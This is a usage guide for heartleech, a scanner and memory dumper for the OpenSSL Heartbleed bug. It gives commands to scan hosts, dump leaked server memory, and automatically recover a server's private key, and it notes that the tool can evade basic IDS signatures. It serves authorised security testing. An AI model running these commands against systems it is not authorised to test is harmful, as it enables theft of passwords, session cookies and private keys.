# Introduction

+ heartleech is a scanner and data dumper for the OpenSSL Heartbleed bug (CVE-2014-0160).
+ It has two jobs: scan hosts to see if they are vulnerable, and download the leaked memory from a vulnerable host.
+ It gives clear verdicts: `VULNERABLE`, `SAFE`, or `INCONCLUSIVE`.
+ It can download leaked data with many threads, then search the dump for private keys.
+ It also supports STARTTLS, IPv6, and SOCKS5 proxies (for example Tor).
+ Heartbleed is an old bug. Current OpenSSL versions are patched. The tool is still useful in labs and on old embedded devices.
+ Use it only on systems that you own, or that you have written permission to test.

# How it works

```
 heartleech  --- TLS heartbeat request with a fake length --->  target
             <--- up to 64 KB of server memory (TLS heartbeat reply) ---
   |
   +--> verdict: VULNERABLE / SAFE / INCONCLUSIVE
   +--> write leaked memory to a dump file
   +--> search the dump for a private key that matches the server certificate
```

+ The TLS heartbeat extension returns bytes from the server process memory. The memory can contain passwords, cookies, session keys, and the server private key.
+ The leak is per request. To get more memory, the tool sends many requests. Each request adds more bytes to the dump file.
+ The `--cert` option gives the tool the server certificate. It then looks for the matching private key in the dumped data.

# Commands

1. **Install on Kali:**
```bash
$ sudo apt install heartleech
```
+ Kali installs the Windows build under `/usr/share/windows-resources/heartleech/heartleech.exe` and a small `heartleech` wrapper.

2. **Show the available commands:**
```bash
$ heartleech
$ ls /usr/share/windows-resources/heartleech/
```

3. **Build from source:**
```bash
$ git clone https://github.com/robertdavidgraham/heartleech.git
$ cd heartleech
$ make
```
+ The build needs a static or local OpenSSL library and `gcc`. See the upstream README for the library order on Kali.

4. **Scan one or more hosts:**
```bash
$ ./heartleech --scan example.com 192.0.2.10 192.0.2.20:443
```
+ The output shows the verdict for each host.

5. **Test a service with STARTTLS:**
```bash
$ ./heartleech --scan mail.example.com:25 --starttls smtp
```
+ STARTTLS support covers protocols such as SMTP, IMAP, and POP3. The option name depends on the build. Check `--help`.

6. **Download leaked memory from a vulnerable host:**
```bash
$ ./heartleech 192.0.2.10 --dump leaked.bin --threads 10
```
+ The tool keeps reconnecting until it reaches the thread limit or the size limit.

7. **Use the automatic key search:**
```bash
$ ./heartleech 192.0.2.10 --autopwn --threads 20
```
+ `--autopwn` fetches the server certificate, downloads leaked memory, and stops when it finds the matching private key.

8. **Search an existing dump with a saved certificate:**
```bash
$ ./heartleech --cert server.pem --read leaked.bin
```
+ Get `server.pem` from the server with `openssl s_client -connect 192.0.2.10:443 -showcerts` or from the browser.

9. **Test a host through a SOCKS5 proxy:**
```bash
$ ./heartleech --scan mail.example.com:25 --proxy 127.0.0.1:9050
```

## Options

+ `--scan <host[:port]> ...` — scan hosts and print a verdict. The default port is 443.
+ `<host>` — with no action flag, download leaked data from this host.
+ `--dump <file>` — write the leaked memory to this file.
+ `--threads <n>` — number of parallel connections.
+ `--read <file>` — scan an existing dump file. Use it with `--cert`.
+ `--cert <file>` — certificate file used to find the matching private key.
+ `--autopwn` — fetch the certificate, dump data, and find the key in one step.
+ `--proxy <host:port>` — use a SOCKS5 proxy.
+ `--help` — full option list. Some option names differ between builds.

## Notes

+ Kali: `sudo apt install heartleech`.
+ Arch: build from the upstream source, or check the AUR.
+ The leaked memory can contain live user sessions, passwords, cookies, and private keys. Store dump files as sensitive data. Delete them when the test ends.
+ A `SAFE` verdict usually means the target is patched. An `INCONCLUSIVE` verdict means the connection failed, the TLS handshake failed, or the reply was not clear. Check the network path before you report a failure.
+ Some IDS signatures look for the heartbeat record type `|18 03|` at the start of a TLS record. Heartleech builds the record differently, so basic signatures can miss it. Do not rely on the tool to test IDS coverage.
+ Modern TLS 1.3 and current OpenSSL libraries are not affected. For current TLS issues, use a current scanner and check the target independently.
